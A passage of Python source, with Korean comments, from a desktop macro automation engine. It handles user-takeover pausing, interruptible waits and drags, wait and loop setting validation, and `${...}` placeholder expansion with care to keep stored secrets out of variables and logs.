        return self.is_running and self._pause_gate.is_set()

    def _stop_for_user_takeover(self):
        """사람이 손을 댔다. '일시정지' 선택이면 멈추지 않고 일시정지하고 False(이어 하면 그 자리부터), 아니면 멈추고 True."""
        if getattr(self, "takeover_pause", False):
            if self.update_status:
                self.update_status("🖐 사용자가 마우스·키보드를 사용해서 일시정지했습니다. "
                                   "Pause 키나 ▶ 재개 버튼으로 일시정지한 위치부터 계속합니다.")
            self.pause_macro()
            return False
        self.stop_cause = "마우스 잡음"
        if self.update_status:
            self.update_status(
                "🖐 마우스를 움직이셔서 자동화를 정지했습니다. "
                "(설정 → 실행에서 이 동작을 끌 수 있습니다)")
        self.stop_macro()
        return True

    def _sleep_with_check(self, target_time, use_antiban):
        if use_antiban:
            target_time += random.uniform(0.0, 0.2)
        start_t = time.perf_counter()
        # 대기가 시작되는 지금이 곧 "매크로가 커서를 둔 자리"다. 커서를 옮기는 호출부가
        # 열여덟 군데라 거기마다 기준점을 갱신하면 반드시 하나를 빠뜨린다 - 여기 한 곳에서
        # 잡으면 액션 종류가 늘어도 저절로 따라온다.
        anchor = self._takeover_anchor()
        while self.is_running:
            # 사람이 마우스를 잡으면 자동화가 주도권을 넘긴다. F10을 기억해 두었다가
            # 누르는 것보다, 손을 대는 순간 물러나는 쪽이 자연스럽다.
            if self._user_took_over(anchor):
                if self._stop_for_user_takeover():
                    break
                anchor = self._takeover_anchor()     # 일시정지 - 아래에서 기다렸다 이어 간다
            # 액션 사이 대기 중에 일시중지를 눌러도 즉시 멈추도록. 멈춰 있던 시간만큼
            # start_t를 밀어줘야 재개 후 남은 대기 시간이 그대로 유지된다(대기가 통째로
            # 날아가거나 두 배로 늘어나지 않게).
            if not self._pause_gate.is_set():
                before = time.perf_counter()
                self._wait_while_paused()
                start_t += time.perf_counter() - before
                if anchor is not None:
                    anchor = self._takeover_anchor()     # 멈춘 동안 사람이 쓴 것은 잡은 게 아니다
            if self._check_and_handle_trigger() and anchor is not None:
                # 트리거가 커서를 옮겼다 - 사람이 잡은 것이 아니다. 기준점을 다시 잡는다.
                anchor = self._takeover_anchor()
            try:
                # 대기 중에도 '전체 실행 시간'을 지킨다 - 예전엔 1시간으로 정해도 액션 뒤 30분 대기를 다 채우고 끝났다.
                self._enforce_global_duration()
            except MacroTriggerException:
                break       # 이미 정지했다(_complete_run). 대기 중에 정지한 것과 같게 끝낸다.
            elapsed = time.perf_counter() - start_t
            remaining = target_time - elapsed
            if remaining <= 0:
                break
            time.sleep(min(remaining, 0.01))

    def _jittered_click_point(self, x, y):
        """클릭할 자리를 "매번 조금씩 다르게" 설정만큼 흔든다. 꾸면 그대로 돌려준다.

        부르는 곳이 여섯 군데라 흔드는 식을 각자 적어 두면 반드시 하나가 뒤처진다 -
        실제로 좌/우/휠 클릭만 혼자 5px를 써서 설정 화면의 약속(3px)을 어기고 있었다.
        그런데 사용자에게는 "작은 버튼이 가끔 안 눌린다"로만 보여서 흔들기를 의심하지
        않는다 - 화면에는 3px라고 적혀 있기 때문이다."""
        if not self.use_antiban:
            return x, y
        return (x + random.randint(-CLICK_JITTER_PX, CLICK_JITTER_PX),
                y + random.randint(-CLICK_JITTER_PX, CLICK_JITTER_PX))

    DRAG_STEP_SECONDS = 0.01

    def _drag_interruptible(self, start, end, duration):
        """왼쪽 버튼을 누른 채 start → end로 duration초 동안 끈다. **도중에 정지하면 바로 멈춘다.**

        예전에는 pyautogui.dragTo(duration=...)를 썼는데, 그 호출은 끝날 때까지 돌아오지 않는다
        (기본 0.5초). 끄는 도중 정지를 누르면 그 0.5초를 다 채운 뒤에야 멈췄다. 화면 녹화
        재생의 드래그는 이미 이렇게 조금씩 옮기며 정지를 확인한다 - 같은 방식이다.

        정지하면 **그 자리에서 버튼을 놓는다**(누른 채로 두면 사용자의 다음 클릭이 끌기가 된다)."""
        sx, sy = start
        ex, ey = end
        self._guard_bound_input((sx, sy))
        self._send_input(pyautogui.moveTo, sx, sy)
        self._send_input(pyautogui.mouseDown, button='left')
        with self._holding_button('left'):
            began = time.perf_counter()
            last = (sx, sy)
            while self.is_running and duration > 0:
                ratio = (time.perf_counter() - began) / duration
                if ratio >= 1.0:
                    break
                point = (int(round(sx + (ex - sx) * ratio)), int(round(sy + (ey - sy) * ratio)))
                if point != last:
                    self._send_input(pyautogui.moveTo, *point)
                    last = point
                time.sleep(self.DRAG_STEP_SECONDS)
            if self.is_running:
                self._send_input(pyautogui.moveTo, ex, ey)

    def _perform_click(self, x, y, use_antiban):
        if use_antiban:
            x, y = self._jittered_click_point(x, y)
        self._guard_bound_input((x, y))
        self._send_input(pyautogui.click, x, y)

    def _send_double_click(self, x, y, background):
        if background:
            hwnd, left, top = background
            self._send_input(window_utils.send_background_double_click, hwnd, int(x) - left, int(y) - top)
        else:
            self._guard_bound_input((x, y))
            self._send_input(pyautogui.doubleClick, x=int(x), y=int(y))

    def _check_global_duration(self):
        # 일시중지 게이트도 같은 이유로 여기에 얹는다(아래 정체 감시와 동일한 근거) - 실행 중인
        # 모든 루프가 이미 이 함수를 부르므로, 여기 한 곳만 막으면 어느 지점에서 멈춰도 통한다.
        self._wait_while_paused()

        # 정체 감시를 여기에 얹는 이유: 이 함수는 실행 중 거의 모든 루프가 이미 부르고 있는
        # 유일한 지점이라 새 스레드를 띄우지 않고도 주기 검사를 걸 수 있다. 실제 검사 본문은
        # _check_variable_stall이 초당 1회로 제한하고, 알림만 보낼 뿐 예외를 던지지 않는다.
        self._check_variable_stall()
        self._enforce_global_duration()

    _single_action_test = False

    def _enforce_global_duration(self):
        """'전체 실행 시간'에 닿았으면 끝낸다(예외로 빠져나간다). 판단 대기처럼 정체 감시를 돌리면 안 되는
        기다림도 이것만은 부른다. 액션 하나 시험 실행은 전체 실행이 아니다(시작 시각이 없다)."""
        left = self._global_duration_left()
        if left is not None and left <= 0:
            self._complete_run("정지했습니다 (설정한 전체 실행 시간에 도달).")
            raise MacroTriggerException()

    def _global_duration_left(self):
        """전체 실행 시간이 끝나기까지 남은 초. 시간으로 정한 실행이 아니면 None."""
        if self.global_loop_mode == "duration" and not self._single_action_test:
            duration = self._active_global_duration_seconds
            if duration is None:
                # Direct callers/tests may ask before _new_global_execution_state has prepared
                # the run. Normal execution uses the cached validated value below.
                duration = float(self.global_loop_duration) * unit_to_seconds_multiplier(
                    getattr(self, "global_loop_duration_unit", "s"))
            return duration - (self._now() - self._global_start_mono)
        return None

    def _calculate_action_wait_time(self, action, run_count):
        interval_mode = action.get("interval_mode", "fixed")
        unit = action.get("interval_unit", "s")
        unit_multiplier = unit_to_seconds_multiplier(unit)
        action_key = action.get("id") or action.get("name") or action.get("type") or "action"
        보일이름 = action_display_name(action, "action")
        raw_fallback = action.get("interval", self.interval)
        try:
            wait_time = float(raw_fallback) * unit_multiplier
        except (TypeError, ValueError, OverflowError):
            wait_time = math.nan
        if not math.isfinite(wait_time) or wait_time < 0:
            self._warn_step(
                f"'{보일이름}'의 고정 대기 시간이 잘못되어 엔진 기본값을 사용합니다",
                ValueError(str(raw_fallback)), once_key=f"interval_badfallback:{action_key}")
            try:
                wait_time = max(0.0, float(self.interval))
            except (TypeError, ValueError, OverflowError):
                wait_time = 0.0
            if not math.isfinite(wait_time):
                wait_time = 0.0
        fallback_wait = wait_time

        if interval_mode == "random":
            try:
                min_unit_mult = unit_to_seconds_multiplier(action.get("interval_min_unit", "s"))
                max_unit_mult = unit_to_seconds_multiplier(action.get("interval_max_unit", "s"))

                # 음수는 0으로 깎는다. 예전엔 min=-3, max=2를 넣으면 뽑힌 값의 절반 이상이
                # 음수로 나왔고, 음수 대기는 그냥 "대기 없음"으로 삼켜졌다(_sleep_with_check가
                # remaining <= 0에서 바로 빠져나온다). 사용자는 "평균 몇 초쯤 쉰다"고 생각하는데
                # 실제로는 쉬지 않고 연타하는 구간이 섞여 나온다 - 화면에도 아무 표시가 없다.
                raw_lo = float(action.get("interval_min", 0.0)) * min_unit_mult
                raw_hi = float(action.get("interval_max", 0.0)) * max_unit_mult
                if not math.isfinite(raw_lo) or not math.isfinite(raw_hi):
                    raise ValueError(f"{raw_lo}, {raw_hi}")
                lo = max(0.0, raw_lo)
                hi = max(0.0, raw_hi)
                wait_time = random.uniform(lo, hi)
            except (TypeError, ValueError, OverflowError) as exc:
                wait_time = fallback_wait
                self._warn_step(
                    f"'{보일이름}'의 랜덤 대기 범위가 잘못되어 고정 대기를 사용합니다",
                    exc, once_key=f"interval_badrandom:{action_key}")
        elif interval_mode == "sequence":
            seq_type = action.get("sequence_type", "arithmetic")
            try:
                seq_start = float(action.get("seq_start", 0.0)) * unit_multiplier
                seq_step = float(action.get("seq_step", 0.0))

                # 등비수열의 공비는 시간이 아니라 **배율**이다. 예전에는 공비에도 단위를 곱해서,
                # 단위를 밀리초로 두면 "2배씩"이 0.002배가 되어 두 번째부터 거의 0초였고,
                # 분으로 두면 120배가 되어 몇 번 만에 계산할 수 없는 값이 됐다. 초 단위에서는
                # 곱하는 값이 1이라 예전과 똑같다.
                if seq_type == "arithmetic":
                    wait_time = seq_start + (seq_step * unit_multiplier * run_count)
                elif seq_type == "geometric":
                    wait_time = seq_start * (seq_step ** run_count)
                elif seq_type == "custom":
                    custom_str = action.get("seq_custom", "")
                    arr = [float(x.strip()) * unit_multiplier for x in custom_str.split(",") if x.strip()]
                    if arr:
                        wait_time = arr[run_count % len(arr)]
                else:
                    raise ValueError(f"알 수 없는 수열 방식: {seq_type}")
                if not math.isfinite(wait_time) or wait_time < 0:
                    raise ValueError(str(wait_time))
            except (AttributeError, TypeError, ValueError, OverflowError) as exc:
                wait_time = fallback_wait
                self._warn_step(
                    f"'{보일이름}'의 수열 대기 설정이 잘못되어 고정 대기를 사용합니다",
                    exc, once_key=f"interval_badsequence:{action_key}")
        elif interval_mode == "expr":
            # fx 수식. 대기 시간은 사용자가 가장 자주 "상황에 따라" 바꾸고 싶어 하는 값이다
            # (네트워크가 느리면 더 기다리기). 변수 조작 액션을 여러 개 만들어 그 결과를
            # 여기 연결하는 것보다 식을 그대로 적는 편이 읽기 쉽다.
            #
            # 계산기는 오늘 만든 것을 그대로 쓴다 - 파이썬 탈출 경로가 막혀 있고,
            # `반복횟수`로 지금이 몇 번째 실행인지도 쓸 수 있다.
            expression = str(action.get("interval_expression") or "").strip()
            try:
                # 수식의 단위는 **고정 대기의 단위와 다르다.** 화면에도 선택칸이 따로 있다.
                # 예전에는 둘이 한 칸(interval_unit)을 나눠 써서, fx를 "분"으로 두면 실패 시
                # 물러날 고정 대기 3초가 조용히 3분이 됐다 - 사용자는 이유를 알 길이 없다.
                # 옛 매크로에는 이 칸이 없으므로 그때는 예전처럼 interval_unit을 쓴다.
                expr_unit = action.get("interval_expr_unit") or unit
                wait_time = expression_wait_seconds(expression, self._expression_names(), run_count, expr_unit)
            except VariableExpressionError as exc:
                # 여기서 매크로를 멈추면 수식 오타 하나로 전체가 죽는다. 대신 기본값으로
                # 가되 **조용히 넘어가지 않는다** - 안 그러면 왜 타이밍이 이상한지 모른다.
                self._warn_step(
                    f"대기 시간 수식을 계산하지 못해 기본값을 사용합니다: {expression}", exc,
                    once_key=f"interval_expr:{expression}")
        elif interval_mode != "fixed":
            self._warn_step(
                f"'{보일이름}'의 대기 방식이 잘못되어 고정 대기를 사용합니다",
                ValueError(str(interval_mode)), once_key=f"interval_badmode:{action_key}")
        return wait_time

    def _action_loop_settings(self, action):
        mode = action.get("loop_mode", "once")
        action_key = action.get("id") or action.get("name") or action.get("type") or "action"
        보일이름 = action_display_name(action, "action")
        if mode not in ("once", "count", "duration"):
            self._warn_step(
                f"'{보일이름}'의 반복 방식이 잘못되어 한 번만 실행합니다",
                ValueError(str(mode)), once_key=f"action_loop_badmode:{action_key}")
            return "once", 1, 0.0

        if mode == "count":
            raw_count = action.get("loop_count", 1)
            try:
                count = int(raw_count)
            except (TypeError, ValueError, OverflowError):
                count = -1
            invalid_count = (
                isinstance(raw_count, bool)
                or (isinstance(raw_count, float) and raw_count != count)
                or count <= 0)
            if invalid_count:
                self._warn_step(
                    f"'{보일이름}'의 반복 횟수가 잘못되어 한 번만 실행합니다",
                    ValueError(str(raw_count)), once_key=f"action_loop_badcount:{action_key}")
                return "once", 1, 0.0
            return mode, count, 0.0

        if mode == "duration":
            raw_duration = action.get("loop_duration", 1.0)
            try:
                duration = float(raw_duration) * unit_to_seconds_multiplier(
                    action.get("loop_duration_unit", "s"))
            except (TypeError, ValueError, OverflowError):
                duration = math.nan
            if not math.isfinite(duration) or duration <= 0:
                self._warn_step(
                    f"'{보일이름}'의 반복 시간이 잘못되어 한 번만 실행합니다",
                    ValueError(str(raw_duration)), once_key=f"action_loop_badduration:{action_key}")
                return "once", 1, 0.0
            return mode, 1, duration

        return mode, 1, 0.0

    def _recording_playback_speed(self, action):
        """Return a finite positive playback multiplier for record/multi actions.

        The editor only offers a few valid choices, but raw_action, old save files, and agent
        patches can bypass that control. A bad multiplier otherwise reaches several divisions in
        the replay loop: negative values remove all waits, infinity makes the recording run
        instantly, and strings/NaN stop the whole macro with an arithmetic error.
        """
        raw_speed = action.get("playback_speed", 1.0)
        try:
            speed = float(raw_speed)
        except (TypeError, ValueError, OverflowError):
            speed = math.nan
        if isinstance(raw_speed, bool) or not math.isfinite(speed) or speed <= 0:
            action_key = action.get("id") or action.get("name") or action.get("type") or "record"
            보일이름 = action_display_name(action, "record")
            self._warn_step(
                f"'{보일이름}'의 녹화 재생 배속이 잘못되어 1배속으로 실행합니다",
                ValueError(bad_value_note(raw_speed)),
                once_key=f"record_bad_speed:{action_key}")
            return 1.0
        return speed

    def _recording_list(self, action, field):
        """Normalize one persisted parallel array used by record/multi actions."""
        value = action.get(field)
        if value is None:
            return []
        if isinstance(value, (list, tuple)):
            return value
        action_key = action.get("id") or action.get("name") or action.get("type") or "record"
        보일이름 = action_display_name(action, "record")
        self._warn_step(
            f"'{보일이름}'의 녹화 데이터({field})가 목록이 아니어서 기본값을 사용합니다",
            ValueError(bad_value_note(value)),
            once_key=f"record_bad_list:{action_key}:{field}")
        return []

    @staticmethod
    def _recorded_path_duration(seconds):
        return max(0.05, min(10.0, seconds))

    def _recording_delay(self, action, value, unit, playback_speed, default_value, field):
        """Convert one recorded delay to finite non-negative seconds with a safe fallback."""
        multiplier = unit_to_seconds_multiplier(unit)
        try:
            seconds = float(value) * multiplier / playback_speed
        except (TypeError, ValueError, OverflowError):
            seconds = math.nan
        if not isinstance(value, bool) and math.isfinite(seconds) and seconds >= 0:
            return seconds

        try:
            fallback = float(default_value) * multiplier / playback_speed
        except (TypeError, ValueError, OverflowError):
            fallback = 0.0
        if not math.isfinite(fallback) or fallback < 0:
            fallback = 0.0
        action_key = action.get("id") or action.get("name") or action.get("type") or "record"
        보일이름 = action_display_name(action, "record")
        self._warn_step(
            f"'{보일이름}'의 녹화 {field}이(가) 잘못되어 기본값을 사용합니다",
            ValueError(bad_value_note(value)),
            once_key=f"record_bad_delay:{action_key}:{field}")
        return fallback

    @staticmethod
    def _saved_coordinate_pair(point):
        if not isinstance(point, (list, tuple)) or len(point) != 2:
            return None
        x, y = point
        if isinstance(x, bool) or isinstance(y, bool):
            return None
        try:
            x_number, y_number = float(x), float(y)
        except (TypeError, ValueError, OverflowError):
            return None
        if not math.isfinite(x_number) or not math.isfinite(y_number):
            return None
        return x_number, y_number

    def _normalized_action_coords(self, action):
        """Return finite coordinate pairs, or an empty list when persisted data is malformed."""
        raw_coords = action.get("coords")
        if raw_coords is None:
            return []
        action_key = action.get("id") or action.get("name") or action.get("type") or "action"
        보일이름 = action_display_name(action, "action")

        def invalid(value):
            self._warn_step(
                f"'{보일이름}'의 좌표 데이터가 잘못되어 이 액션의 좌표 입력을 건너뜁니다",
                ValueError(bad_value_note(value)),
                once_key=f"action_bad_coords:{action_key}")
            return []

        if not isinstance(raw_coords, (list, tuple)):
            return invalid(raw_coords)
        normalized = []
        for point in raw_coords:
            coordinates = self._saved_coordinate_pair(point)
            if coordinates is None:
                return invalid(point)
            normalized.append(coordinates)
        return normalized

    # ── ${...} 자리표시자 끼워넣기 ──────────────────────────────────
    # 소수를 글자로 옮길 때 남길 유효숫자. `%g`의 기본값 6은 **돈을 망가뜨린다** -
    # 99999.99가 "100000"이 되고 1234567.891이 "1.23457e+06"이 된다(실측). 둘 다
    # 조용히 일어나서, 사용자는 엉뚱한 금액이 입력된 뒤에야 알게 된다.
    #
    # 그렇다고 repr()을 쓰면 0.1+0.2가 "0.30000000000000004"로 나간다. 12자리는 현실의
    # 금액·수량을 그대로 살리면서 그 2진 소수 찌꺼기는 감춘다. 규칙은 workflow_inputs.format_number 한 곳에 있다.
    VALUE_SIGNIFICANT_DIGITS = workflow_inputs.SIGNIFICANT_DIGITS

    @staticmethod
    def format_variable_value(value):
        """변수 값을 **사람이 적었을 법한 모양**으로 글자화한다.

        숫자 변수는 내부적으로 float다. 그대로 str()하면 3이 "3.0"으로 나가는데,
        수량·페이지 번호·주문 개수를 그렇게 입력하면 받는 쪽이 거절한다. 사용자는
        자기가 3을 넣었다고 생각하므로 원인을 찾을 길이 없다."""
        if isinstance(value, float):
            return workflow_inputs.format_number(value)
        if value is None:
            return ""
        return str(value)

    # 자격증명이 **변수로** 들어가는 길을 막는다.
    #
    # 변수는 저장되고 보여지는 값이다: macro_data_dict()에 실려 매크로 파일로 저장되고,
    # /api/state로 화면과 AI에게 나가고, 진단 패키지의 current_macro.json에도 담긴다.
    # 그래서 여기서 `${비밀:...}`을 풀면 도움말이 한 약속 - "실행하는 순간에만 실제 값으로
    # 바뀝니다", "저장한 값은 다시 보여주지 않습니다" - 이 그대로 깨진다.
    # 실측: 변수에 값 저장(직접 입력)에 `${비밀:회사토큰}`을 적고 실행한 뒤 저장하면, 매크로
    # 파일 안에 `"토큰": "S3cretPassw0rd-abc123"`이 평문으로 남았다.
    #
    # **풀지 않고 원문을 담아두는 것도 답이 아니다.** _expand_placeholders는 한 번만
    # 훑으므로(그 주석 참고), 그 변수를 나중에 `${변수}`로 쓰면 `${비밀:이름}`이라는
    # 글자가 비밀번호 칸에 그대로 입력된다 - 조용히 틀린다. 그래서 담지 않고 거절한다.
    # 쓰려는 자리(붙여넣기·실행 인자 등)에 `${비밀:이름}`을 바로 적으면 된다.
    # ── 실행 입력과 공용 값 조회기 (4.0b) ─────────────────────────────────
    # 실행 중 값이 필요한 모든 자리(글자 펼치기·변수 조건·변수 조작 수식·대기 수식·목록 반복)가
    # **이 한 규칙**으로 찾는다: 변수(실행 중 바뀜) → 실행 입력(시작 때 정해져 바뀌지 않음).
    # 자리마다 따로 찾으면 언젠가 한 곳만 고쳐진다.

    def _prepare_run_inputs(self, run_inputs, dry_run):
        """선언에 맞춰 이번 실행의 입력 값을 확정한다. 시작할 수 없으면 알리고 None."""
        if not self.inputs:
            return {}, []
        values, secrets, errors = workflow_inputs.resolve_run_inputs(
            self.inputs, run_inputs or {}, mode="rehearsal" if dry_run else "live")
        if errors:
            self._refuse_start(
                    "⚠️ 실행에 필요한 입력이 맞지 않아 시작하지 않았습니다: "
                    + "; ".join(e["message"] for e in errors))
            return None
        return values, secrets

    def _apply_run_inputs(self, values, secret_names):
        secret_names = set(secret_names or ())
        self._run_inputs = {k: v for k, v in (values or {}).items() if k not in secret_names}
        self._run_secret_inputs = {k: v for k, v in (values or {}).items() if k in secret_names}
        types = {d["name"]: d["type"] for d in self.inputs}
        for name, value in self._run_inputs.items():
            # 같은 이름의 변수가 선언돼 있으면 입력은 그 변수의 **시작값**이다. 그 뒤로는 변수가 앞선다.
            if name in self.variables:
                self.variables[name] = workflow_inputs.seed_value(types.get(name, "text"), value)
                self._mark_variable_changed(name)

    MASK_MIN_SECRET_LEN = 4      # 이보다 짧은 값은 가리지 않는다 - '1'·'yes' 같은 흔한 글자가 온 변수에서 지워진다

    def _mask_known_secrets(self, text):
        """이번 실행에서 펼친 저장 비밀번호와 비밀 입력 값을 ●●●●로 바꾼다(긴 것부터)."""
        known = set(self.__dict__.get("_resolved_secrets") or ()) | {
            v for v in self.run_secret_values() if len(v) >= self.MASK_MIN_SECRET_LEN}
        if not known:
            return text
        from backend.credentials import spellings_of
        for value in spellings_of(frozenset(known)):
            if value in text:
                text = text.replace(value, "●●●●")
        return text

    def run_secret_values(self):
        """지금 실행 중인 비밀 입력 값들 - 로그를 가리는 쪽(서버)이 쓴다. 다른 데로 내보내지 않는다."""
        return [v for v in self._run_secret_inputs.values() if isinstance(v, str) and v]

    def _uses_secret_input(self, text):
        """이 칸이 이번 실행의 비밀 입력을 쓰는가(값이 아니라 `${이름}`으로 판단한다)."""
        names = self._run_secret_inputs
        return bool(names) and any(
            m.group(1).strip() in names for m in PLACEHOLDER_RE.finditer("" if text is None else str(text)))

    @staticmethod
    def _secret_safe_error(exc):
        """비밀 입력이 든 동작의 오류. 원문에는 펼친 경로·명령·값이 섞일 수 있어서 **종류만** 남긴다
        (값이 1~2글자여도 새지 않게, 글자 바꿔치기가 아니라 처음부터 넣지 않는다)."""
        return RuntimeError(f"{type(exc).__name__} — 비밀 입력이 든 동작이라 자세한 오류 문구는 저장하지 않습니다")

    def _runtime_lookup(self, name, *, allow_secrets=False):
        """(찾음, 값). 값은 **형식 그대로**(숫자·불리언·글자). 비밀 입력은 allow_secrets일 때만."""
        if name in self.variables:
            return True, self.variables[name]
        if name in self._run_inputs:
            return True, self._run_inputs[name]
        if allow_secrets and name in self._run_secret_inputs:
            return True, self._run_secret_inputs[name]
        return False, None

    def _runtime_text(self, value):
        """글자 자리에 넣을 모양. 숫자는 변수 표기(3.0 → "3"), 불리언은 true/false."""
        if isinstance(value, bool):
            return workflow_inputs.value_text(value)
        return self.format_variable_value(value)

    def _expression_names(self):
        """수식이 읽을 이름표. 실행 입력 위에 변수를 덮는다(같은 이름이면 변수가 앞선다).
        비밀 입력은 넣지 않는다 - 계산 결과나 오류 문구로 새어 나갈 수 있다."""
        names = {k: workflow_inputs.expression_value(v) for k, v in self._run_inputs.items()}
        names.update(self.variables)
        return names

    def _whole_placeholder_value(self, text):
        """글 전체가 `${이름}` 하나뿐이면 (찾음, 형식 있는 값). 아니면 (False, None).
        견줄 값처럼 형식이 중요한 자리에서 글자로 펼쳤다가 다시 읽는 일을 피한다."""
        if not isinstance(text, str):
            return False, None
        match = PLACEHOLDER_RE.fullmatch(text.strip())
        if not match or match.group(1).strip().startswith(SECRET_PREFIX):
            return False, None
        return self._runtime_lookup(match.group(1).strip())

    @staticmethod
    def _comparable_pair(left, right):
        """불리언이 한쪽에만 있으면 다른 쪽에 맞춘다: 켜기/끄기 글자면 불리언끼리, 숫자면 1/0,
        그 밖의 글자면 true/false 글자로. 둘 다 불리언이 아니면 그대로(지금 규칙)."""
        def as_bool_word(value):
            if isinstance(value, str):
                word = value.strip().casefold()
                if word in ("true", "on"):
                    return True
                if word in ("false", "off"):
                    return False
            return None

        def numeric(value):
            if isinstance(value, bool):
                return None
            if isinstance(value, (int, float)):
                return float(value)
            if isinstance(value, str):
                try:
                    return float(value.strip())
                except ValueError:
                    return None
            return None

        if isinstance(left, bool) == isinstance(right, bool):
            return left, right

        def align(flag, other):
            word = as_bool_word(other)
            if word is not None:
                return flag, word
            number = numeric(other)
            if number is not None:
                return (1.0 if flag else 0.0), number
            return workflow_inputs.value_text(flag), other

        if isinstance(left, bool):
            return align(left, right)
        b, a = align(right, left)
        return a, b

    def _refuses_secret_into_variable(self, text, *, var_name, label, once_key):
        """`${비밀:...}`이나 비밀 입력이 들어 있으면 알리고 True. 없으면 False."""
        for match in PLACEHOLDER_RE.finditer("" if text is None else str(text)):
            if match.group(1).strip() in self._run_secret_inputs:
                self._warn_step(
                    f"'{label}': 비밀 입력은 변수에 저장할 수 없습니다"
                    " (변수에 저장하면 매크로 파일과 화면에 그대로 표시됩니다)",
                    ValueError("사용하려는 위치에 ${입력이름}을 바로 입력하세요"),
                    once_key=once_key)
                return True
            if match.group(1).strip().startswith(SECRET_PREFIX):
                self._warn_step(
                    f"'{label}': 비밀번호·API 키는 변수에 저장할 수 없습니다"
                    " (변수에 저장하면 매크로 파일과 화면에 그대로 표시됩니다)",
                    ValueError("사용하려는 위치에 ${비밀:이름}을 바로 입력하세요"),
                    once_key=once_key)
                return True
        return False

    def _expand_placeholders(self, text, *, label="", allow_secrets=True, secret_inputs=False):
        """실행 직전에 `${변수}`와 `${비밀:이름}`을 실제 값으로 바꾼다.

        **한 번만 훑는다.** 바꿔 넣은 값을 다시 훑지 않으므로, 화면에서 OCR로 읽어온
        글자나 클립보드 내용에 우연히(또는 누가 일부러 화면에 띄워서) `${비밀:회사비번}`이
        들어 있어도 그것은 자격증명으로 해석되지 않고 글자 그대로 남는다. 변수부터 펼친 뒤
        그 결과를 다시 비밀 해석기에 통과시키면 정확히 그 구멍이 생긴다.

        **모르는 이름은 `${그대로}` 둔다.** 조용히 빈 값으로 바꾸면 "붙여넣기는 됐는데
        아무것도 안 들어갔다"가 되어, 사용자는 대상 프로그램을 의심하게 된다. 오타가
        눈에 보이는 편이 낫다 - 실행 로그에도 한 번 남긴다.

        비밀을 못 찾으면 **예외를 낸다**(부르는 쪽이 실행을 접는다). 빈 자리로 두고
        진행하면 빈 비밀번호로 로그인을 시도하게 된다.
        """
        text = "" if text is None else str(text)
        if "${" not in text:
            return text  # 흔한 경우를 정규식 없이 빠져나간다

        if allow_secrets and self._mentions_secret(text):
            recording_media.secret_boundary()
        missing = []
        blocked = []

        def swap(match):
            if match.group(0) == LITERAL_DOLLAR:
                return "$"
            name = match.group(1).strip()
            if name.startswith(SECRET_PREFIX):
                if not allow_secrets:
                    return match.group(0)
                resolver = getattr(self, "secret_resolver", None)
                if not resolver:
                    # 해석기가 없는 곳(시험·CLI)에서는 원문 그대로 둔다. 기존
                    # _launch_program의 동작과 같다.
                    return match.group(0)
                value = resolver(match.group(0))
                if isinstance(value, str) and value != match.group(0) and len(value) >= self.MASK_MIN_SECRET_LEN:
                    self.__dict__.setdefault("_resolved_secrets", set()).add(value)
                return value
            found, value = self._runtime_lookup(name, allow_secrets=allow_secrets and secret_inputs)
            if found:
                return self._runtime_text(value)
            if name in self._run_secret_inputs:
                # 비밀 입력은 **값을 실제로 넣는 동작**(붙여넣기·웹 입력값·프로그램 실행·명령)에서만
                # 펼친다(secret_inputs=True). 알림·파일·텍스트 가공·창 찾기·설명·변수 쪽에서는 이름
                # 그대로 둔다 - 그런 자리는 값이 문구·파일·변수로 남는 길이라서다.
                if allow_secrets:
                    blocked.append(name)
                return match.group(0)
            missing.append(name)
            return match.group(0)

        result = _FILL_RE.sub(swap, text)
        if blocked:
            names = ", ".join(f"${{{n}}}" for n in dict.fromkeys(blocked))
            self._warn_step(
                f"'{label}': 비밀 입력({names})은 붙여넣기·웹 입력값·프로그램 실행·명령에서만 추가합니다 "
                f"- 이 칸에는 이름 그대로 둡니다",
                ValueError("secret input not allowed here"), once_key=f"secret_input_blocked:{label}:{names}")
        if missing and secret_inputs:
            # 값을 **실제로 내보내는 자리**(붙여넣기·웹 입력값·프로그램 실행·명령)에서 없는 이름은 실패다. 예전엔
            # "주문 ${주문번호} 처리 완료"가 글자 그대로 ERP·웹 폼에 저장되고 실행은 '끝까지 돎'이었다(4차 점검 A5).
            where = f"'{label}': " if label else ""
            raise ValueError(f"{where}그런 변수가 없어 추가하지 않았습니다: "
                             + ", ".join(f"${{{n}}}" for n in dict.fromkeys(missing))
                             + " - 변수 이름을 확인하세요")
        if missing and self.update_status:
            where = f"'{label}': " if label else ""
            self.update_status(
                f"⚠️ {where}그런 변수가 없어 텍스트 그대로 둡니다: "
                + ", ".join(f"${{{n}}}" for n in dict.fromkeys(missing)))
        return result

    @staticmethod
    def _unfilled_message(label, exc):
        """${…} 자리를 채우지 못해 실행하지 않았을 때의 글. 없는 변수(ValueError)도 '보안 키를 찾지 못해'라고 해서
        변수 이름을 틀린 사용자가 보안 키 보관함을 찾아봤다(2027-01-01)."""
        if isinstance(exc, ValueError):
            return f"'{label}': 없는 변수를 사용해 실행하지 않았습니다"
        return f"'{label}': 보안 키 보관함에서 보안 키를 찾지 못해 실행하지 않았습니다"

    def _launch_program(self, action):
        """▶️ 프로그램/파일을 연다. 켜기만 하고 **기다리지 않는다**(기다림은 신호 조건의 몫).

        `path`는 실행 파일만이 아니라 문서·폴더·바로가기도 된다 - Windows가 알아서 연결된
        프로그램으로 연다. 그래서 "엑셀 파일 열기" 같은 것도 이 액션 하나로 된다.
        """
        import subprocess, os
        name = action.get("name", "프로그램 실행")
        # `${변수}`와 `${비밀:이름}`을 실제 값으로 바꾼다. **비밀은 여기가 유일한 해석
        # 지점이다** - 매크로 파일에도 로그에도 이름만 남고, 실제 값은 이 줄 다음부터 이
        # 함수가 끝날 때까지 메모리에만 있다.
        # 문구에 쓸 모습은 비밀(보관함·비밀 입력)을 펼치지 않은 글이다 - 값이 몇 글자든 문구에 안 들어간다.
        shown_path = self._expand_placeholders(action.get("path") or "", label=name, allow_secrets=False).strip()
        secret_used = self._uses_secret_input(action.get("path")) or self._uses_secret_input(action.get("args"))
        try:
            path = self._expand_placeholders(action.get("path") or "", label=name, secret_inputs=True).strip()
            args = self._expand_placeholders(action.get("args") or "", label=name, secret_inputs=True)
        except Exception as exc:
            self._step_failed(action, 
                self._unfilled_message(name, exc), exc,
                once_key=f"launch_secret_{name}")
            return

        if not path:
            self._step_failed(action, f"'{name}': 실행할 프로그램 경로가 비어 있습니다",
                                 ValueError("path"), once_key=f"launch_nopath_{name}")
            return
        # 🪟 창 표시 대기 - 켜기 **전에** 지금 떠 있는 창을 적어 둔다(새로 뜬 창을 가리려면).
        wait_plan = self._launch_wait_plan(action, name)
        try:
            if args:
